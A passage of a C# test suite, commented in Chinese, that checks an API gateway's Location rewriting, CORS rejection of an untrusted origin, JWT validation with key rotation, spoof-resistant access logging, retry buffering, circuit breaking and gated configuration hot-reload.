        // 同主机但 scheme 不同（后端误发 http）应收敛为当前 https 公网入口
        var sameFeature = new TestResponseFeature();
        var sameContext = new DefaultHttpContext();
        sameContext.Features.Set<IHttpResponseFeature>(sameFeature);
        sameContext.Request.Method = "GET";
        sameContext.Request.Scheme = "https";
        sameContext.Request.Host = new HostString("gw.example.com");
        var sameMw = new LocationRewriteMiddleware(async c =>
        {
            c.Response.StatusCode = StatusCodes.Status302Found;
            c.Response.Headers.Location = "http://gw.example.com/next";
            await sameFeature.TriggerOnStartingAsync();
            sameFeature.HasStarted = true;
        }, options);
        await sameMw.Invoke(sameContext);
        Equal("https://gw.example.com/next", sameFeature.Headers.Location.ToString(),
            "同主机 Location 应收敛到请求的公网 scheme");

        // 显式规则（含相对 Location）
        var ruleFeature = new TestResponseFeature();
        var ruleContext = new DefaultHttpContext();
        ruleContext.Features.Set<IHttpResponseFeature>(ruleFeature);
        ruleContext.Request.Method = "GET";
        ruleContext.Request.Host = new HostString("gw.example.com");
        var ruleMw = new LocationRewriteMiddleware(async c =>
        {
            c.Response.StatusCode = StatusCodes.Status302Found;
            c.Response.Headers.Location = "/internal/old/path";
            await ruleFeature.TriggerOnStartingAsync();
            ruleFeature.HasStarted = true;
        }, new LocationRewriteOptions
        {
            Enabled = true,
            UseRequestHostAsPublic = false,
            Rules = new[] { new LocationRewriteRule { Match = "/internal/old", Replace = "/public/new" } }
        });
        await ruleMw.Invoke(ruleContext);
        Equal("/public/new/path", ruleFeature.Headers.Location.ToString(), "显式前缀规则应生效");
    }

    private static async Task TestCorsOriginsAndVary()
    {
        var options = new CorsOptions
        {
            AllowedOrigins = new[] { "https://app.example" },
            AllowedMethods = new[] { "GET", "POST" },
            AllowedHeaders = new[] { "Content-Type" }
        };

        // 1) 不匹配的来源：不得下发 Access-Control-Allow-Origin: null，且必须带 Vary: Origin。
        var feature = new TestResponseFeature();
        var denied = new DefaultHttpContext();
        denied.Features.Set<IHttpResponseFeature>(feature);
        denied.Request.Method = "GET";
        denied.Request.Headers.Origin = "https://evil.example";
        var deniedCalls = 0;
        var deniedMw = new CorsMiddleware(async c =>
        {
            deniedCalls++;
            // 模拟下游（YARP 复制上游头）覆盖掉入口写入的 Vary，OnStarting 必须兜底补回。
            c.Response.Headers.Vary = "Accept-Encoding";
            await feature.TriggerOnStartingAsync();
            feature.HasStarted = true;
        }, options);
        await deniedMw.Invoke(denied);
        Equal(1, deniedCalls, "非预检请求应继续调用下游");
        Check(!feature.Headers.ContainsKey("Access-Control-Allow-Origin"),
            "不匹配来源不得写入 Access-Control-Allow-Origin（尤其不能是 null）");
        Check(!feature.Headers.ContainsKey("Access-Control-Allow-Methods")
              && !feature.Headers.ContainsKey("Access-Control-Allow-Headers"),
            "不匹配来源不应下发 Allow-Methods / Allow-Headers");
        var deniedVary = feature.Headers.Vary.ToString();
        Check(deniedVary.Contains("Accept-Encoding", StringComparison.OrdinalIgnoreCase)
              && deniedVary.Contains("Origin", StringComparison.OrdinalIgnoreCase),
            $"Vary 应同时保留下游的 Accept-Encoding 与 Origin，实际：{deniedVary}");

        // 2) 允许的来源：回显精确 Origin，并带 CORS 头与 Vary: Origin。
        var allowedFeature = new TestResponseFeature();
        var allowed = new DefaultHttpContext();
        allowed.Features.Set<IHttpResponseFeature>(allowedFeature);
        allowed.Request.Method = "GET";
        allowed.Request.Headers.Origin = "https://app.example";
        var allowedMw = new CorsMiddleware(c =>
        {
            c.Response.Headers.Vary = "Origin"; // 下游重复添加 Origin 不应产生重复项
            return Task.CompletedTask;
        }, options);
        await allowedMw.Invoke(allowed);
        Equal("https://app.example", allowedFeature.Headers["Access-Control-Allow-Origin"].ToString(),
            "允许来源应回显请求 Origin");
        Equal("GET,POST", allowedFeature.Headers["Access-Control-Allow-Methods"].ToString(),
            "应下发配置的 Allow-Methods");
        Equal("Content-Type", allowedFeature.Headers["Access-Control-Allow-Headers"].ToString(),
            "应下发配置的 Allow-Headers");
        Equal("Origin", allowedFeature.Headers.Vary.ToString(), "Vary: Origin 不应重复追加");

        // 3) 不匹配来源的预检：204、无 CORS 头、不调用下游。
        var preflightCalls = 0;
        var preflight = new DefaultHttpContext();
        preflight.Request.Method = "OPTIONS";
        preflight.Request.Headers.Origin = "https://evil.example";
        preflight.Response.Body = new MemoryStream();
        var preflightMw = new CorsMiddleware(_ => { preflightCalls++; return Task.CompletedTask; }, options);
        await preflightMw.Invoke(preflight);
        Equal(0, preflightCalls, "预检请求不应转发到下游");
        Equal(StatusCodes.Status204NoContent, preflight.Response.StatusCode, "预检返回 204");
        Check(!preflight.Response.Headers.ContainsKey("Access-Control-Allow-Origin"),
            "拒绝的预检不得包含 ACAO");
        Check(preflight.Response.Headers.Vary.ToString().Contains("Origin", StringComparison.OrdinalIgnoreCase),
            "预检响应也应带 Vary: Origin");

        // 4) 无 Origin 且配置了白名单：不下发 ACAO，但仍需 Vary: Origin 防缓存污染。
        var noOrigin = new DefaultHttpContext();
        noOrigin.Request.Method = "GET";
        noOrigin.Response.Body = new MemoryStream();
        var noOriginMw = new CorsMiddleware(_ => Task.CompletedTask, options);
        await noOriginMw.Invoke(noOrigin);
        Check(!noOrigin.Response.Headers.ContainsKey("Access-Control-Allow-Origin"),
            "无 Origin 请求不应下发 ACAO");
        Check(noOrigin.Response.Headers.Vary.ToString().Contains("Origin", StringComparison.OrdinalIgnoreCase),
            "无 Origin 的响应也要 Vary: Origin");

        // 5) 空列表保持通配语义。
        var wildcard = new DefaultHttpContext();
        wildcard.Request.Method = "GET";
        wildcard.Response.Body = new MemoryStream();
        var wildcardMw = new CorsMiddleware(_ => Task.CompletedTask, new CorsOptions());
        await wildcardMw.Invoke(wildcard);
        Equal("*", wildcard.Response.Headers["Access-Control-Allow-Origin"].ToString(),
            "AllowedOrigins 为空时保持通配 *");
    }

    private static async Task TestJwtHs256CacheAndAuth()
    {
        // 32 个纯字母数字字符：旧实现会误判成 Base64；新默认按 UTF-8 原文解释。
        const string secret = "0123456789abcdef0123456789abcdef";
        var rawKey = Encoding.UTF8.GetBytes(secret);
        var now = DateTimeOffset.UtcNow.ToUnixTimeSeconds();
        var token = CreateJwt(new { alg = "HS256", typ = "JWT" },
            new { sub = "alice", exp = now + 300 }, data => HmacSign(rawKey, data));

        var options = new JwtOptions { Enabled = true, Secret = secret };
        Check(JwtToken.TryValidate(token, options, out var subject),
            "auto 模式对无 Base64 标记的纯字母数字密钥应按 UTF-8 校验");
        Equal("alice", subject, "应返回 sub 声明");

        // 显式 UTF-8 也应一致。
        options.SecretEncoding = "utf8";
        Check(JwtToken.TryValidate(token, options, out subject), "显式 utf8 应校验通过");

        // 显式 Base64：同一密钥字符串以 Base64 解码后的 24 字节作为 HMAC key。
        options.SecretEncoding = "base64";
        var decodedKey = Convert.FromBase64String(secret);
        var base64Token = CreateJwt(new { alg = "HS256", typ = "JWT" },
            new { sub = "base64-user", exp = now + 300 }, data => HmacSign(decodedKey, data));
        Check(JwtToken.TryValidate(base64Token, options, out subject), "显式 base64 应校验通过");
        Equal("base64-user", subject, "返回 base64 token 的 sub");
        Check(!JwtToken.TryValidate(token, options, out _), "显式 base64 不应接受按 UTF-8 原文签名的 token");

        // 热重载改密钥：同一 JwtOptions 实例上的缓存必须失效重建。
        var newSecret = "fedcba9876543210fedcba9876543210";
        var newKey = Encoding.UTF8.GetBytes(newSecret);
        var newToken = CreateJwt(new { alg = "HS256", typ = "JWT" },
            new { sub = "bob", exp = now + 300 }, data => HmacSign(newKey, data));
        options.SecretEncoding = "utf8";
        options.Secret = newSecret;
        Check(!JwtToken.TryValidate(token, options, out _), "密钥变更后旧 token 必须失效");
        Check(JwtToken.TryValidate(newToken, options, out subject), "密钥变更后新 token 应立即可用");
        Equal("bob", subject, "新 token 的 sub");

        // 错误密钥编码不能静默回退。
        options.SecretEncoding = "base64";
        options.Secret = "not-base64!";
        Check(!JwtToken.TryValidate(newToken, options, out _), "非法 base64 密钥应校验失败");

        // 中间件：有效 Bearer 透传 sub；无效/缺失返回 401 且不调用下游。
        var validOptions = new AuthOptions { Jwt = new JwtOptions { Enabled = true, Secret = secret, SecretEncoding = "utf8" } };
        var nextCalls = 0;
        var mw = new JwtAuthMiddleware(c =>
        {
            nextCalls++;
            Equal("alice", c.Request.Headers["X-Jwt-Sub"].ToString(), "应把 sub 写入 X-Jwt-Sub 头");
            return Task.CompletedTask;
        }, validOptions);
        var okCtx = new DefaultHttpContext();
        okCtx.Request.Headers.Authorization = "Bearer " + token;
        okCtx.Response.Body = new MemoryStream();
        await mw.Invoke(okCtx);
        Equal(1, nextCalls, "有效 JWT 应放行");
        Equal("alice", okCtx.Items["JwtSubject"], "JwtSubject 应写入 Items");

        var rejectCtx = new DefaultHttpContext();
        rejectCtx.Request.Headers.Authorization = "Bearer bad.token.value";
        rejectCtx.Response.Body = new MemoryStream();
        await mw.Invoke(rejectCtx);
        Equal(1, nextCalls, "无效 JWT 不应调用下游");
        Equal(StatusCodes.Status401Unauthorized, rejectCtx.Response.StatusCode, "无效 JWT 返回 401");
        Equal("Bearer", rejectCtx.Response.Headers.WWWAuthenticate.ToString(), "应返回 WWW-Authenticate");
    }

    private static async Task TestJwtRs256PoolAndRotation()
    {
        using var rsa1 = RSA.Create(2048);
        using var rsa2 = RSA.Create(2048);
        var pem1 = rsa1.ExportSubjectPublicKeyInfoPem();
        var pem2 = rsa2.ExportSubjectPublicKeyInfoPem();

        var token1 = CreateRs256Token(rsa1, "rsa-user");
        var options = new JwtOptions { Enabled = true, PublicKeyPem = pem1 };

        // 首次调用解析公钥；随后多线程并发校验，确保 RSA 实例不会因共享而互相破坏。
        Check(JwtToken.TryValidate(token1, options, out var subject), "RS256 首次校验应通过");
        Equal("rsa-user", subject, "RS256 sub");

        var tasks = Enumerable.Range(0, 16).Select(_ => Task.Run(() =>
        {
            for (var i = 0; i < 8; i++)
            {
                Check(JwtToken.TryValidate(token1, options, out var s) && s == "rsa-user",
                    "并发 RS256 校验必须全部通过（RSA 实例池隔离）");
            }
        })).ToArray();
        await Task.WhenAll(tasks);

        // 裸 Base64 SPKI 回退路径。
        var rawPemOptions = new JwtOptions
        {
            Enabled = true,
            PublicKeyPem = Convert.ToBase64String(rsa1.ExportSubjectPublicKeyInfo())
        };
        Check(JwtToken.TryValidate(token1, rawPemOptions, out _), "裸 Base64 SPKI 公钥应可解析");

        // 热重载换公钥：旧 token 失效，新公钥签发的 token 生效。
        var token2 = CreateRs256Token(rsa2, "rotated-user");
        options.PublicKeyPem = pem2;
        Check(!JwtToken.TryValidate(token1, options, out _), "公钥轮换后旧 token 必须失效");
        Check(JwtToken.TryValidate(token2, options, out subject), "公钥轮换后新 token 应立即生效");
        Equal("rotated-user", subject, "轮换后 sub");

        // 非法 PEM 直接拒绝且不抛异常。
        options.PublicKeyPem = "not a pem";
        Check(!JwtToken.TryValidate(token2, options, out _), "非法公钥应校验失败");
    }

    private static async Task TestNginxAccessLogTrustAndRotation()
    {
        var dir = NewTempDir();
        try
        {
            var path = Path.Combine(dir, "access.log");
            var options = new NginxAccessLogOptions
            {
                Enabled = true,
                Path = path,
                Format = "combined"
            };

            // 1) remote_addr 只认 Connection.RemoteIpAddress（ForwardedHeaders 还原结果），
            //    绝不读取未受信任的原始 X-Forwarded-For。
            using (var writer = new NginxAccessLogWriter(options))
            {
                var mw = new NginxAccessLogMiddleware(async c =>
                {
                    c.Response.StatusCode = StatusCodes.Status200OK;
                    await c.Response.WriteAsync("ok");
                }, options, writer);

                var ctx = new DefaultHttpContext();
                ctx.Request.Method = "GET";
                ctx.Request.Path = "/api/x";
                ctx.Request.QueryString = new QueryString("?a=1");
                ctx.Request.Protocol = "HTTP/1.1";
                ctx.Request.Headers["X-Forwarded-For"] = "1.2.3.4"; // 外部伪造，必须被忽略
                ctx.Request.Headers["User-Agent"] = "test-agent";
                ctx.Connection.RemoteIpAddress = IPAddress.Parse("203.0.113.9");
                ctx.Response.Body = new MemoryStream();

                await mw.Invoke(ctx);
            }

            var lines = File.ReadAllLines(path);
            Equal(1, lines.Length, "应写出 1 行访问日志");
            Check(lines[0].StartsWith("203.0.113.9 - - [", StringComparison.Ordinal),
                "remote_addr 必须是连接对端（或浏览器已还原的）IP：" + lines[0]);
            Check(!lines[0].Contains("1.2.3.4", StringComparison.Ordinal),
                "原始 X-Forwarded-For 不得污染访问日志");
            Check(lines[0].Contains("\"GET /api/x?a=1 HTTP/1.1\" 200 2", StringComparison.Ordinal),
                "请求行/状态码/响应字节统计应正确：" + lines[0]);

            // 2) 轮转：达到 MaxFileBytes 后滚动到 .1，继续写新文件，Dispose 时刷盘。
            var rotateDir = NewTempDir();
            try
            {
                var rotatePath = Path.Combine(rotateDir, "access.log");
                var rotateOptions = new NginxAccessLogOptions
                {
                    Path = rotatePath,
                    MaxFileBytes = 120,
                    RetainedFiles = 2
                };
                using (var writer = new NginxAccessLogWriter(rotateOptions))
                {
                    for (var i = 0; i < 5; i++) writer.WriteLine("line-" + i + "-" + new string('x', 40));
                }
                Check(File.Exists(rotatePath), "当前日志文件应存在");
                Check(File.Exists(rotatePath + ".1"), "超过阈值后应轮转出 .1 文件");
                Check(File.ReadAllLines(rotatePath).Length >= 1, "轮转后新文件仍应有内容");
                Check(File.ReadAllText(rotatePath + ".1").Contains("line-0-", StringComparison.Ordinal),
                    "最早写入的内容应进入轮转文件");
            }
            finally
            {
                TryDelete(rotateDir);
            }
        }
        finally
        {
            TryDelete(dir);
        }
    }

    private static byte[] HmacSign(byte[] key, byte[] data)
    {
        using var hmac = new HMACSHA256(key);
        return hmac.ComputeHash(data);
    }

    private static string CreateJwt(object header, object payload, Func<byte[], byte[]> signer)
    {
        var headerPart = Base64UrlEncode(JsonSerializer.SerializeToUtf8Bytes(header));
        var payloadPart = Base64UrlEncode(JsonSerializer.SerializeToUtf8Bytes(payload));
        var data = Encoding.UTF8.GetBytes(headerPart + "." + payloadPart);
        return headerPart + "." + payloadPart + "." + Base64UrlEncode(signer(data));
    }

    private static string CreateRs256Token(RSA rsa, string subject)
    {
        return CreateJwt(
            new { alg = "RS256", typ = "JWT" },
            new { sub = subject, exp = DateTimeOffset.UtcNow.AddMinutes(5).ToUnixTimeSeconds() },
            data => rsa.SignData(data, HashAlgorithmName.SHA256, RSASignaturePadding.Pkcs1));
    }

    private static string Base64UrlEncode(byte[] bytes)
        => Convert.ToBase64String(bytes).TrimEnd('=').Replace('+', '-').Replace('/', '_');

    private static async Task TestRetryPoolReuseIsolation()
    {
        var options = new RetryOptions
        {
            Enabled = true,
            MaxRetries = 1,
            RetryOnConnectionError = true,
            RetryableStatusCodes = new[] { 502, 504 }
        };

        // 缓冲流对象池化后，每个请求结束必须彻底复位，避免把上一次的前缀/直通标志带给下一个请求。
        for (var round = 0; round < 12; round++)
        {
            // 1) 502 -> 200 重放（本次请求会占用前缀缓冲）
            var replaySink = new MemoryStream();
            var replayCtx = new DefaultHttpContext();
            replayCtx.Features.Set<IHttpResponseBodyFeature>(new StreamResponseBodyFeature(replaySink));
            replayCtx.Request.Method = "GET";
            var attempts = 0;
            var replayMw = new RetryMiddleware(async c =>
            {
                attempts++;
                if (attempts == 1)
                {
                    c.Response.StatusCode = StatusCodes.Status502BadGateway;
                    await c.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("bad-" + round));
                    return;
                }
                c.Response.StatusCode = StatusCodes.Status200OK;
                await c.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("ok-" + round));
            }, options);
            await replayMw.Invoke(replayCtx);
            Equal(2, attempts, "502 应触发一次重试");
            Equal("ok-" + round, Encoding.UTF8.GetString(replaySink.ToArray()),
                "重放请求不得混入上次或首次失败的缓冲内容");

            // 2) 紧随其后的 200 必须直接透传，且不能带出上一请求的残留前缀
            var passSink = new MemoryStream();
            var passCtx = new DefaultHttpContext();
            passCtx.Features.Set<IHttpResponseBodyFeature>(new StreamResponseBodyFeature(passSink));
            passCtx.Request.Method = "GET";
            var passCalls = 0;
            var passMw = new RetryMiddleware(async c =>
            {
                passCalls++;
                c.Response.StatusCode = StatusCodes.Status200OK;
                await c.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("plain-" + round));
            }, options);
            await passMw.Invoke(passCtx);
            Equal(1, passCalls, "200 响应不应重试");
            Equal("plain-" + round, Encoding.UTF8.GetString(passSink.ToArray()), "200 直通内容必须完整且无残留");

            // 3) 超过 64KB 前缀上限的大响应切直通
            var bigSink = new MemoryStream();
            var bigCtx = new DefaultHttpContext();
            bigCtx.Features.Set<IHttpResponseBodyFeature>(new StreamResponseBodyFeature(bigSink));
            bigCtx.Request.Method = "GET";
            var bigPayload = new byte[100_000];
            Array.Fill(bigPayload, (byte)(round + 1));
            var bigMw = new RetryMiddleware(async c =>
            {
                c.Response.StatusCode = StatusCodes.Status200OK;
                await c.Response.Body.WriteAsync(bigPayload);
            }, options);
            await bigMw.Invoke(bigCtx);
            Equal((long)bigPayload.Length, bigSink.Length, "大响应应切换直通并完整写出");
            Check(bigSink.ToArray().AsSpan().IndexOfAnyExcept((byte)(round + 1)) < 0, "大响应内容不得被污染");

            // 4) 异常路径丢弃半截前缀且抛错；之后的请求仍能正常工作
            var errSink = new MemoryStream();
            var errCtx = new DefaultHttpContext();
            errCtx.Features.Set<IHttpResponseBodyFeature>(new StreamResponseBodyFeature(errSink));
            errCtx.Request.Method = "GET";
            var errMw = new RetryMiddleware(async c =>
            {
                c.Response.StatusCode = StatusCodes.Status200OK;
                await c.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("half"));
                throw new IOException("reset");
            }, options);
            var threw = false;
            try { await errMw.Invoke(errCtx); }
            catch (IOException) { threw = true; }
            Check(threw, "不可重试异常应向上抛出");
            Equal(0L, errSink.Length, "异常路径不得把半截前缀写给客户端");

            var afterSink = new MemoryStream();
            var afterCtx = new DefaultHttpContext();
            afterCtx.Features.Set<IHttpResponseBodyFeature>(new StreamResponseBodyFeature(afterSink));
            afterCtx.Request.Method = "GET";
            var afterMw = new RetryMiddleware(async c =>
            {
                c.Response.StatusCode = StatusCodes.Status200OK;
                await c.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("after-" + round));
            }, options);
            await afterMw.Invoke(afterCtx);
            Equal("after-" + round, Encoding.UTF8.GetString(afterSink.ToArray()), "异常请求之后缓冲流应干净复位可复用");
        }
    }

    private static async Task TestMetricsMiddlewareTiming()
    {
        var (metrics, _, _) = NewMetrics();
        var middleware = new MetricsMiddleware(async _ => await Task.Delay(25),
            new MetricsOptions { Enabled = true }, metrics);

        var context = NewContext("/timing");
        await middleware.Invoke(context);

        var snapshot = metrics.GetSnapshot();
        Equal(1L, snapshot.TotalRequests, "总请求数应 +1");
        Equal(0L, snapshot.InFlight, "请求结束后并发计数应归零");
        Equal(1L, snapshot.StatusCodes[200], "状态码应计入 200");
        Check(snapshot.TotalDurationMs >= 15, "单调时间戳换算的耗时应反映真实请求时长: " + snapshot.TotalDurationMs);
    }

    private static async Task TestRetryPoolParallelIsolation()
    {
        var options = new RetryOptions
        {
            Enabled = true,
            MaxRetries = 1,
            RetryOnConnectionError = true,
            RetryableStatusCodes = new[] { 502, 504 }
        };
        // 共享同一个中间件实例，32 路并发且在请求中间强制线程切换（Task.Yield），
        // 让租用与归还在不同线程上发生，压测 TLS 槽 + 共享池的并发正确性。
        var middleware = new RetryMiddleware(async c =>
        {
            var tag = c.Request.Headers["X-Case"].ToString();
            if (tag.StartsWith("retry-", StringComparison.Ordinal))
            {
                if (c.Items["second"] is null)
                {
                    c.Items["second"] = true;
                    c.Response.StatusCode = StatusCodes.Status502BadGateway;
                    await c.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("bad-prefix"));
                    await Task.Yield();
                    return;
                }
                c.Response.StatusCode = StatusCodes.Status200OK;
                await Task.Yield();
                await c.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("ok-" + tag));
                return;
            }
            c.Response.StatusCode = StatusCodes.Status200OK;
            await Task.Yield();
            await c.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("plain-" + tag));
        }, options);

        var tasks = new Task[32];
        for (var worker = 0; worker < tasks.Length; worker++)
        {
            var w = worker;
            tasks[w] = Task.Run(async () =>
            {
                for (var i = 0; i < 20; i++)
                {
                    var tag = ((w + i) % 2 == 0 ? "retry-" : "plain-") + w + "-" + i;
                    var sink = new MemoryStream();
                    var ctx = new DefaultHttpContext();
                    ctx.Features.Set<IHttpResponseBodyFeature>(new StreamResponseBodyFeature(sink));
                    ctx.Request.Method = "GET";
                    ctx.Request.Headers["X-Case"] = tag;
                    await middleware.Invoke(ctx);
                    var expected = tag.StartsWith("retry-", StringComparison.Ordinal) ? "ok-" + tag : "plain-" + tag;
                    Equal(expected, Encoding.UTF8.GetString(sink.ToArray()), "并发请求输出不得混入其它请求的前缀: " + tag);
                }
            });
        }
        await Task.WhenAll(tasks);
    }

    private static async Task TestCorrelationIdConcurrentUnique()
    {
        var middleware = new CorrelationIdMiddleware(_ => Task.CompletedTask,
            new CorrelationIdOptions { Enabled = true });
        var results = new string[8 * 200];
        var tasks = new Task[8];
        for (var t = 0; t < tasks.Length; t++)
        {
            var worker = t;
            tasks[t] = Task.Run(async () =>
            {
                for (var i = 0; i < 200; i++)
                {
                    var ctx = NewContext("/corr-par");
                    await middleware.Invoke(ctx);
                    var id = ctx.Response.Headers["X-Request-ID"].ToString();
                    Equal(32, id.Length, "并发生成的链路 ID 应为 32 位");
                    foreach (var ch in id)
                    {
                        Check((ch >= '0' && ch <= '9') || (ch >= 'a' && ch <= 'f'),
                            "并发生成的 ID 只应包含小写十六进制字符");
                    }
                    results[worker * 200 + i] = id;
                }
            });
        }
        await Task.WhenAll(tasks);
        var unique = new HashSet<string>(results, StringComparer.Ordinal);
        Equal(results.Length, unique.Count, "多线程并发生成的链路 ID 不得重复");
        Check(CorrelationContext.RequestId is null, "并发请求结束后必须清理 AsyncLocal 中的链路 ID");
    }

    private static async Task TestCorrelationIdGeneration()
    {
        var middleware = new CorrelationIdMiddleware(_ => Task.CompletedTask,
            new CorrelationIdOptions { Enabled = true });

        var seen = new HashSet<string>(StringComparer.Ordinal);
        for (var i = 0; i < 200; i++)
        {
            var ctx = NewContext("/corr");
            await middleware.Invoke(ctx);
            var id = ctx.Response.Headers["X-Request-ID"].ToString();
            Equal(32, id.Length, "生成的链路 ID 应为 32 位");
            foreach (var ch in id)
            {
                Check((ch >= '0' && ch <= '9') || (ch >= 'a' && ch <= 'f'),
                    "生成 ID 只应包含小写十六进制字符: " + id);
            }
            Check(seen.Add(id), "链路 ID 在进程内不得重复");
        }
        Check(CorrelationContext.RequestId is null, "请求结束后必须清理 AsyncLocal 中的链路 ID");

        var passthrough = NewContext("/corr");
        passthrough.Request.Headers["X-Request-ID"] = "client-trace-123";
        await middleware.Invoke(passthrough);
        Equal("client-trace-123", passthrough.Response.Headers["X-Request-ID"].ToString(), "合法入站 ID 应原样透传");

        var tooLong = NewContext("/corr");
        tooLong.Request.Headers["X-Request-ID"] = new string('a', 200);
        await middleware.Invoke(tooLong);
        var regenerated = tooLong.Response.Headers["X-Request-ID"].ToString();
        Check(regenerated.Length == 32 && regenerated.All(c => (c >= '0' && c <= '9') || (c >= 'a' && c <= 'f')),
            "超长入站 ID 应被拒绝并重新生成 32 位十六进制");
    }

    private static Task TestCircuitBreakerFastPath()
    {
        var options = new CircuitBreakerOptions
        {
            Enabled = true,
            FailureThreshold = 2,
            OpenSeconds = 1,
            HalfOpenMaxRequests = 1,
            FailureStatusCodes = new[] { StatusCodes.Status503ServiceUnavailable }
        };
        var registry = new CircuitBreakerRegistry(options);
        var breaker = registry.GetOrAdd("/api");

        // Closed 快路径：放行且成功回执不改变状态
        for (var i = 0; i < 1000; i++)
        {
            Check(breaker.AllowRequest(out var generation), "Closed 状态应放行");
            Equal(0L, generation, "非半开探测不应带代编号");
            breaker.RecordSuccess(generation);
        }
        Equal(CircuitBreakerState.Closed, breaker.State, "成功回执不应改变 Closed 状态");

        // 阈值计数与清零语义不得被快路径绕过
        breaker.RecordFailure(0);
        Equal(CircuitBreakerState.Closed, breaker.State, "未达阈值仍应为 Closed");
        breaker.RecordSuccess(0);
        breaker.RecordFailure(0);
        Equal(CircuitBreakerState.Closed, breaker.State, "成功回执应清零累计失败次数");
        breaker.RecordFailure(0);
        Equal(CircuitBreakerState.Open, breaker.State, "连续失败达阈值应打开");
        Check(!breaker.AllowRequest(out _), "Open 状态应快速失败");

        Check(ReferenceEquals(breaker, registry.GetOrAdd("/api")), "同一路径前缀应复用同一熔断器实例");
        return Task.CompletedTask;
    }

    // ------------------------------------------------------------------ 热重载闸门

    private static Task TestGatedReverseProxyConfiguration()
    {
        const string initial = """
        {
          "ReverseProxy": {
            "Routes": { "api": { "ClusterId": "c1", "Match": { "Path": "/api/{**catch-all}" } } },
            "Clusters": { "c1": { "Destinations": { "d1": { "Address": "http://127.0.0.1:5101" } } } }
          }
        }
        """;
        const string next = """
        {
          "ReverseProxy": {
            "Routes": { "api2": { "ClusterId": "c2", "Match": { "Path": "/api2/{**catch-all}" } } },
            "Clusters": { "c2": { "Destinations": { "d1": { "Address": "http://127.0.0.1:5102" } } } }
          }
        }
        """;

        var startup = new ConfigurationBuilder()
            .AddJsonStream(new MemoryStream(Encoding.UTF8.GetBytes(initial)))
            .Build();
        var gated = new GatedReverseProxyConfiguration(startup);
        Equal("c1", gated.Section["Routes:api:ClusterId"], "启动配置应复制到受保护副本");

        var changes = 0;
        using var subscription = ChangeToken.OnChange(
            () => gated.Section.GetReloadToken(),
            () => Interlocked.Increment(ref changes));

        gated.ApplyJson(next);

        Equal(1, Volatile.Read(ref changes), "ApplyJson 必须触发变更令牌让 YARP 重新加载");
        Equal("c2", gated.Section["Routes:api2:ClusterId"], "新路由应生效");
        Equal("http://127.0.0.1:5102", gated.Section["Clusters:c2:Destinations:d1:Address"], "新集群应生效");
        Check(gated.Section["Routes:api:ClusterId"] is null, "旧路由必须被移除");
        var routeKeys = gated.Section.GetSection("Routes").GetChildren().Select(c => c.Key).ToArray();
        Check(routeKeys.Length == 1 && routeKeys[0] == "api2", "路由集合应只保留新路由");
        Check(startup["ReverseProxy:Routes:api:ClusterId"] == "c1", "宿主原始配置不应被修改");
        return Task.CompletedTask;
    }

    private static Task TestHotReloadGatesReverseProxy()
    {
        var root = Path.Combine(Path.GetTempPath(), "gw-hotreload-test-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(root);
        var configPath = Path.Combine(root, "appsettings.json");

        static string Config(int perMinute, string route, string cluster) => $$"""
        {
          "Gateway": { "RateLimit": { "PerMinute": {{perMinute}} } },
          "ReverseProxy": {
            "Routes": { "{{route}}": { "ClusterId": "{{cluster}}", "Match": { "Path": "/{{route}}/{**catch-all}" } } },
            "Clusters": { "{{cluster}}": { "Destinations": { "d1": { "Address": "http://127.0.0.1:5101" } } } }
          }
        }
        """;

        var v1 = Config(100, "api", "c1");
        var v2 = Config(200, "api2", "c2");
        const string invalid = """
        {
          "Gateway": { "RateLimit": { "PerMinute": 300 } },
          "ReverseProxy": {
            "Routes": { "api3": { "ClusterId": "missing", "Match": { "Path": "/api3/{**catch-all}" } } },
            "Clusters": { "c1": { "Destinations": { "d1": { "Address": "http://127.0.0.1:5101" } } } }
          }
        }
        """;
        File.WriteAllText(configPath, v1, new UTF8Encoding(false));

        GatewayHotReload? reload = null;
        try
        {
            var shared = new GatewayOptions();
            var rate = new RateLimitState(new RateLimitOptions());
            var ip = new IpFilterState(new IpFilterOptions());
            var concurrency = new ConcurrencyLimitState(new ConcurrencyLimitOptions());
            var circuits = new CircuitBreakerRegistry(new CircuitBreakerOptions());
            var snapshots = new ConfigSnapshotStore(configPath, new ConfigAuditOptions { Enabled = false });

            var startup = new ConfigurationBuilder()
                .AddJsonStream(new MemoryStream(Encoding.UTF8.GetBytes(v1)))
                .Build();
            var gated = new GatedReverseProxyConfiguration(startup);
            var applied = new List<string>();
            reload = new GatewayHotReload(
                configPath, shared, rate, ip, concurrency, circuits,
                content =>
                {
                    var ok = ConfigValidator.Validate(configPath, validateTls: false, out var err, out _, content);
                    return (ok, err);
                },
                snapshots, null,
                content =>
                {
                    lock (applied) applied.Add(content);
                    gated.ApplyJson(content);
                });

            Equal(100, shared.RateLimit.PerMinute, "启动配置应映射到共享选项");

            // 合法变更：无论文件监听还是手动兜底触发，最终只应用一次。
            File.WriteAllText(configPath, v2, new UTF8Encoding(false));
            var deadline = DateTime.UtcNow.AddSeconds(4);
            while (reload.ReloadCount < 1 && DateTime.UtcNow < deadline)
            {
                reload.Reload(out _);
                Thread.Sleep(100);
            }

            Equal(1, reload.ReloadCount, "合法变更应恰好应用一次");
            Check(reload.LastError is null, "合法变更不应留下错误");
            string[] appliedAfterValid;
            lock (applied) appliedAfterValid = applied.ToArray();
            Equal(1, appliedAfterValid.Length, "合法变更应只回调一次 onApplied");
            Equal(v2, appliedAfterValid[0], "onApplied 收到的必须是刚校验通过的同一份文本");
            Equal("c2", gated.Section["Routes:api2:ClusterId"], "合法变更应更新 YARP 配置副本");
            Check(gated.Section["Routes:api:ClusterId"] is null, "旧路由应被移除");
            Equal(200, shared.RateLimit.PerMinute, "合法变更应更新治理选项");
            Equal(200, rate.PerMinute, "限流状态应发布新配额");

            // 非法变更（引用不存在的 cluster）：必须被闸门拦截且不触碰 YARP 配置。
            File.WriteAllText(configPath, invalid, new UTF8Encoding(false));
            deadline = DateTime.UtcNow.AddSeconds(4);
            var blocked = false;
            while (DateTime.UtcNow < deadline)
            {
                if ((reload.LastError ?? string.Empty).Contains("unknown ClusterId", StringComparison.OrdinalIgnoreCase))
                {
                    blocked = true;
                    break;
                }
                var ok = reload.Reload(out var reloadError);
